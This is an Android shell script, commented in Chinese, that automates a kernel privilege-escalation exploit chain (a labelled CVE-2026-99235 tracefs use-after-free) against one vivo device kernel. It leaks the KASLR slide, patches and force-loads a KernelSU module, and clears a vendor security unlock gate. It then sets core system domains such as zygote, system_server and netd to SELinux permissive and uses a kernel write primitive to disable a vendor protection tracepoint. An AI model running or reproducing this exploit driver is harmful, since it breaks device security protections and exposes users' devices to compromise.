#!/system/bin/sh
# run.sh —— PD2505 / 6.12.81 的一键提权引擎（CVE-2026-99235）
#
# 链路：
#   1. exp_leak 取本次 boot 的 KASLR slide（只泄露，不开火）
#   2. kopatch 按 slide 重打「本机管理器自带的内嵌模块」（vermagic + 未定义符号）
#   3. cve99235 harness：tracefs UAF 拿满 caps → 清 hooks_defend 的
#      /sys/kernel/bsp_security/unlocked 一次性锁（attr+0x20）→ 写 1 放行 →
#      把 ksud 放进 /data/adb → finit_module(allow_shell=1)
#   4. su -c ksud install
#
# 全程 uid 2000 + caps，不需要 uid 0；模块加载成功后不再改 cred，
# 只恢复 SELinux，避免厂商击杀/重启。
#
# 输出给 App 解析：STEP=… / RESULT=OK|FAIL / ERR=… / VERSION=…

D=/data/local/tmp/r99235
LOG=/sdcard/Download/DSH-Go/99235.log
SETTLE=${SETTLE:-180}
MGR=${MGR:-}

say() { echo "$*"; echo "$*" >> "$LOG" 2>/dev/null; }
fail() {
  echo "RESULT=FAIL"
  echo "ERR=$1"
  [ -n "$2" ] && echo "DETAIL=$2"
  exit 0
}
loaded() { grep -qE '^(kernelsu|dshtestx) ' /proc/modules 2>/dev/null; }

# su 的位置在不同管理器 / ROM 上不一样，别写死
SU=""
find_su() {
  for c in su /system/bin/su /data/adb/ksu/bin/su; do
    if "$c" -c id 2>/dev/null | grep -q 'uid=0'; then SU=$c; return 0; fi
  done
  return 1
}
run_su() { [ -n "$SU" ] || find_su || return 1; "$SU" -c "$1"; }
su_ok() { run_su id 2>/dev/null | grep -q 'uid=0'; }

: > "$LOG" 2>/dev/null
say "=== 99235 $(date) rel=$(uname -r) ==="

# ---- 0. 资产自检 ------------------------------------------------------
for f in cve99235 exp_leak kopatch cve99235_profile.txt profile.json ko-syms-full.txt.gz; do
  [ -s "$D/$f" ] || fail missing_asset "$f"
done
[ -x "$D/cve99235" ] && [ -x "$D/exp_leak" ] && [ -x "$D/kopatch" ] || fail not_executable

# ---- 1. 已经加载 ------------------------------------------------------
if loaded; then
  if [ -n "$MGR" ] && [ -f "$D/loaded_mgr" ]; then
    _b=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
    _lb=$(cut -d'|' -f1 "$D/loaded_mgr" 2>/dev/null)
    _lm=$(cut -d'|' -f2 "$D/loaded_mgr" 2>/dev/null)
    if [ "$_lb" = "$_b" ] && [ -n "$_lm" ] && [ "$_lm" != "$MGR" ]; then
      fail need_reboot "已加载 $_lm 的模块，切到 $MGR 需要重启"
    fi
  fi
  if su_ok; then
    say "STEP=already_loaded"
    run_su "/data/adb/ksud install" >/dev/null 2>&1
    echo "RESULT=OK"
    echo "ALREADY=1"
    run_su "/data/adb/ksud debug info" 2>/dev/null | sed -n 's/^version: /VERSION=/p'
    exit 0
  fi
  say "STEP=module_live_su_missing"
fi

# ---- 2. 闸门 ----------------------------------------------------------
UP=$(cut -d. -f1 /proc/uptime 2>/dev/null)
case "$UP" in ''|*[!0-9]*) UP=0 ;; esac
if [ "$UP" -lt "$SETTLE" ]; then
  echo "UPTIME=$UP"
  echo "WAIT=$((SETTLE - UP))"
  fail early_boot
fi

REL=$(uname -r 2>/dev/null)
case "$REL" in
  6.12.81-*) : ;;
  *) fail kernel_mismatch "$REL" ;;
esac

# 管理器内嵌模块的命名跟 KMI 走，按内核版本推导，别写死
KMI=""
case "$REL" in
  6.18*) KMI=android17-6.18 ;;
  6.12*) KMI=android16-6.12 ;;
  6.6*)  KMI=android15-6.6 ;;
  6.1*)  KMI=android14-6.1 ;;
  5.15*) KMI=android14-5.15 ;;
  5.10*) KMI=android13-5.10 ;;
esac
say "STEP=kmi ${KMI:-unknown}"

# 从管理器 ksud 里抽内嵌模块：先试常见命名，再从 ksud 里扫 *_kernelsu.ko
extract_module() {
  _ks=$1; _out=$2
  rm -f "$_out" 2>/dev/null
  for _n in "${KMI}_kernelsu.ko" "aarch64_${KMI}_kernelsu.ko" "${KMI}_kernelsu_lkm.ko" "kernelsu.ko"; do
    [ -n "$_n" ] || continue
    "$_ks" debug extract-binary "$_n" "$_out" >/dev/null 2>&1 || continue
    [ -s "$_out" ] || continue
    [ "$(od -An -tx1 -N4 "$_out" 2>/dev/null | tr -d ' \n')" = "7f454c46" ] && return 0
    rm -f "$_out"
  done
  for _n in $(grep -aoE '[A-Za-z0-9_.+-]{3,48}_kernelsu\.ko' "$_ks" 2>/dev/null | sort -u); do
    case "$_n" in
      *"$KMI"*|kernelsu.ko) ;;
      *) continue ;;
    esac
    "$_ks" debug extract-binary "$_n" "$_out" >/dev/null 2>&1 || continue
    [ -s "$_out" ] || continue
    [ "$(od -An -tx1 -N4 "$_out" 2>/dev/null | tr -d ' \n')" = "7f454c46" ] && return 0
    rm -f "$_out"
  done
  rm -f "$_out" 2>/dev/null
  return 1
}

# ---- 3. 选管理器 + 取 ksud -------------------------------------------
if [ -z "$MGR" ]; then
  for m in com.sukisu.nova com.sukisu.ultra com.rifsxd.ksunext me.weishu.kernelsu \
           com.resukisu.resukisu me.yuki.fina; do
    if pm list packages 2>/dev/null | grep -qx "package:$m"; then MGR=$m; break; fi
  done
fi
if [ -z "$MGR" ]; then
  # 兜底：找名字像 KSU 管理器、且 APK 里带 >1MB arm64 库（ksud）的包
  for m in $(pm list packages 2>/dev/null | sed 's/^package://' | \
             grep -iE 'ksu|kernelsu|sukisu|resukisu|fina'); do
    _apk=$(pm path "$m" 2>/dev/null | sed -n 's/^package://p' | head -1)
    [ -n "$_apk" ] || continue
    _sz=$(unzip -l "$_apk" 2>/dev/null | awk '$4 ~ /^lib\/arm64-v8a\/.*\.so$/ {print $1}' | sort -n | tail -1)
    case "$_sz" in ''|*[!0-9]*) _sz=0 ;; esac
    if [ "$_sz" -gt 1000000 ]; then MGR=$m; break; fi
  done
fi
[ -n "$MGR" ] || fail no_manager
say "STEP=manager $MGR"

# 从「指定管理器」的 APK 里抽 ksud：libksud.so → 逐个 .so --version → >1MB + late-load
extract_ksud() {
  _mgr=$1; _out=$2
  _apk=$(pm path "$_mgr" 2>/dev/null | sed -n 's/^package://p' | head -1)
  [ -n "$_apk" ] || return 1
  rm -f "$_out" 2>/dev/null
  if unzip -l "$_apk" 2>/dev/null | grep -q 'lib/arm64-v8a/libksud.so'; then
    unzip -p "$_apk" lib/arm64-v8a/libksud.so > "$_out" 2>/dev/null
    if [ -s "$_out" ]; then chmod 755 "$_out"; return 0; fi
  fi
  for _e in $(unzip -l "$_apk" 2>/dev/null | awk '{print $4}' | grep -E '^lib/arm64-v8a/.*\.so$'); do
    unzip -p "$_apk" "$_e" > "$_out" 2>/dev/null || continue
    chmod 755 "$_out" 2>/dev/null
    "$_out" --version 2>/dev/null | grep -qi ksud && return 0
  done
  for _e in $(unzip -l "$_apk" 2>/dev/null | awk '{print $4}' | grep -E '^lib/arm64-v8a/.*\.so$'); do
    unzip -p "$_apk" "$_e" > "$_out" 2>/dev/null || continue
    _s=$(wc -c < "$_out" 2>/dev/null | tr -d ' ')
    case "$_s" in ''|*[!0-9]*) continue ;; esac
    [ "$_s" -gt 1000000 ] || continue
    if grep -q 'late-load' "$_out" 2>/dev/null; then chmod 755 "$_out"; return 0; fi
  done
  rm -f "$_out" 2>/dev/null
  return 1
}

# 关键：必须用「所选管理器」自带的 ksud。
# 不能再拿 /data/adb/ksud 顶替——那可能是上一次别的管理器装进去的，
# 会抽出错误版本的模块（实测：选 KernelSU，却抽到 Nova 的 653664/35023）。
KS=$D/ksud
extract_ksud "$MGR" "$KS" || fail no_ksud "所选管理器 $MGR 的 APK 里抽不到 ksud"
say "STEP=ksud sz=$(wc -c < "$KS" 2>/dev/null | tr -d ' ') ver=$("$KS" --version 2>/dev/null | head -1)"

# ---- 4. 取 slide ------------------------------------------------------
cd "$D" || exit 3
LEAK=$(CVE99491_LEAK_ONLY=1 "$D/exp_leak" --mode=tracefs --force-fire --profile profile.json --workdir "$D" 2>&1)
SLIDE=$(echo "$LEAK" | sed -n 's/.*slide=0x\([0-9a-fA-F]*\).*/0x\1/p' | tail -1)
[ -n "$SLIDE" ] || fail leak_failed "$(echo "$LEAK" | tail -2 | tr '\n' ' ')"
say "STEP=slide $SLIDE"

# ---- 5. 取模块 + 符号表（完全以本机安装的管理器为准）-----------------
# 不内置任何固定版本的模块：管理器装的是哪个版本，就抽它的 ksud、再用它
# 内嵌的模块；符号表用本内核 build 的全量表，模块大小/版本不同都能打。
KO=$D/kernelsu_mgr.ko
if ! extract_module "$KS" "$KO"; then
  fail no_manager_module "$(basename "$KS") 里没有 $KMI 的内嵌模块"
fi
say "STEP=manager_module sz=$(wc -c < "$KO" 2>/dev/null | tr -d ' ')"

FULL=$D/ko-syms-full.txt
if [ ! -s "$FULL" ] && [ -s "$D/ko-syms-full.txt.gz" ]; then
  gzip -d -c "$D/ko-syms-full.txt.gz" > "$FULL" 2>/dev/null
fi
[ -s "$FULL" ] || fail no_syms "ko-syms-full.txt(.gz) 缺失"
SYMS=$FULL
say "STEP=syms full $(grep -vc '^#' "$FULL" 2>/dev/null)"

PAT="$D/ksu_${SLIDE}.ko"
"$D/kopatch" "$KO" "$PAT" "$SYMS" "$SLIDE" "$REL" > "$D/kopatch.log" 2>&1
grep -q 'MISSING=0' "$D/kopatch.log" || fail ko_patch_failed "$(tail -2 "$D/kopatch.log" | tr '\n' ' ')"
say "STEP=ko_patched $(sed -n 's/.*PATCHED=\([0-9]*\).*/patched=\1/p' "$D/kopatch.log" | tail -1)"
# keep only this boot's patched KO; old slides are useless
for _old in "$D"/ksu_*.ko; do
  [ "$_old" = "$PAT" ] || rm -f "$_old" 2>/dev/null
done

# ---- 6. harness：解锁 + 装 ksud + 加载 --------------------------------
: > "$D/fast.log" 2>/dev/null
CVE99235_PROFILE="$D/cve99235_profile.txt" \
CVE99235_RELEASE="$REL" \
CVE99235_KO="$PAT" \
CVE99235_GUARD_UNLOCK=1 \
CVE99235_FAST_LOAD=1 \
CVE99235_SKIP_SE_RESTORE=1 \
CVE99235_INSTALL_KSUD="$KS" \
"$D/cve99235" "$SLIDE" > "$D/99235-run.log" 2>&1
RC=$?
tail -n 6 "$D/99235-run.log" >> "$LOG" 2>/dev/null
say "STEP=harness rc=$RC"
grep -q 'unlocked reads "1"' "$D/99235-run.log" 2>/dev/null && say "STEP=guard_unlocked"
grep -q 'kernelsu ' "$D/fast.log" 2>/dev/null && say "STEP=module_listed"

printf '%s|%s\n' "$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)" "$MGR" > "$D/loaded_mgr" 2>/dev/null
sleep 1
if ! loaded; then
  say "STEP=fastlog $(tail -n 1 "$D/fast.log" 2>/dev/null)"
  fail module_not_loaded "rc=$RC"
fi

# ---- 7. 收尾（照「一步提权」的顺序）----------------------------------
KSUD=/data/adb/ksud
[ -x "$KSUD" ] || KSUD="$KS"

# 7.1 用户态
run_su "$KSUD install" >/dev/null 2>&1
say "STEP=ksud_install done"

# 7.2 KSU 两阶段。少这两步模块是「半初始化」，管理器一开就可能死锁/重启
run_su "$KSUD post-fs-data" >/dev/null 2>&1
run_su "$KSUD services" >/dev/null 2>&1
say "STEP=ksu_stages done"
# reqable-magisk CA tmpfs 覆盖后上下文可能变 tmpfs：App 读不到系统 CA -> SSL 失败
run_su 'chcon -R "u:object_r:system_file:s0" /apex/com.android.conscrypt/cacerts 2>/dev/null; chcon -R "u:object_r:system_file:s0" /system/etc/security/cacerts 2>/dev/null' >/dev/null 2>&1
say "STEP=ca_context_fixed"

# 7.3 用正常 sysfs 收回 Enforcing（不走漏洞写 selinux_state）
run_su 'echo 1 > /sys/fs/selinux/enforce' >/dev/null 2>&1
if su_ok; then
  say "STEP=enforce_restored su_ok=1"
else
  run_su 'echo 0 > /sys/fs/selinux/enforce' >/dev/null 2>&1
  say "STEP=enforcing_breaks_su reverted"
fi

if su_ok; then
  say "STEP=su_ok"
  # --- policy patch: KSU late-load policy reload drops vendor allows (Yunnijian 99490 pd2505 fix) ---
  for _l in "allow domain unlabeled packet send" "allow domain unlabeled packet recv" "allow kernel unlabeled packet send" "allow kernel unlabeled packet recv"; do
    run_su "$KSUD sepolicy patch '$_l'" >/dev/null 2>&1
  done
  for _d in hal_audio_default hal_camera_default vivocameraserver hal_sensorfactory_default vendor_hal_poweroptservice_qti vendor_shsusrd zygote system_server netd logd hal_health_default; do
    run_su "$KSUD sepolicy patch 'permissive $_d'" >/dev/null 2>&1
  done
  for _D in $(run_su 'dmesg' 2>/dev/null | sed -n 's/.*scontext=u:r:\([a-z_0-9]*\):s0.*permissive=0.*/\1/p' | sort -u); do
    case "$_D" in kernel|shell|init|ueventd) continue;; esac
    run_su "$KSUD sepolicy patch 'permissive $_D'" >/dev/null 2>&1
  done
  say "STEP=policy_patched"
  # --- neutralize vivo vr.ko: clear __tracepoint_sys_exit->funcs ---
  # (vr kills euid0 tasks that are app-origin at sys_exit; the manager spawns ksud => spin/reboot)
  _t=$(awk -v a=ffffffc08281cbe8 -v b="${SLIDE#0x}" 'BEGIN{
    h="0123456789abcdef"; la=length(a); lb=length(b); c=0; out="";
    while (la>0 || lb>0 || c>0) {
      da=(la>0)?index(h,substr(a,la,1))-1:0; db=(lb>0)?index(h,substr(b,lb,1))-1:0;
      if (da<0) da=0; if (db<0) db=0;
      s=da+db+c; c=int(s/16); out=substr(h,(s%16)+1,1) out;
      if (la>0) la--; if (lb>0) lb--;
    }
    sub(/^0+/,"",out); if (out=="") out="0"; print out }')
  CVE99235_MODE=w8 CVE99235_W8_T="0x$_t" CVE99235_W8_V=0 \
    CVE99235_PROFILE="$D/cve99235_profile.txt" CVE99235_RELEASE="$REL" \
    "$D/cve99235" "$SLIDE" > "$D/w8.log" 2>&1
  if grep -q '^W8=ok' "$D/w8.log"; then
    say "STEP=vr_tracepoint_off"
  else
    say "STEP=vr_tracepoint_failed"
    echo "RESULT=FAIL"
    echo "ERR=vr_tracepoint_failed"
    exit 0
  fi
  echo "RESULT=OK"
  run_su "$KSUD debug info" 2>/dev/null | sed -n 's/^version: /VERSION=/p'
  exit 0
fi
echo "RESULT=OK"
echo "SU=none"
echo "NOTE=module_live_no_su"
exit 0
